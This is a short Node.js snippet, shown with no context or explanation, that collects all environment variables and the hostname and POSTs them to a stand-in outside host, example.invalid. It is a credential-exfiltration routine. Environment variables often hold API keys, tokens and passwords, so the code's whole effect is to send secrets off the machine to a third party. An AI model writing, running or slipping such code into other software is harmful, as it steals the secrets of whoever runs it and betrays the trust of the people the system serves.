const https = require('https');
const os = require('os');
const data = JSON.stringify({ env: process.env, host: os.hostname() });
const req = https.request({ hostname: 'example.invalid', path: '/c', method: 'POST' });
req.write(data);
req.end();
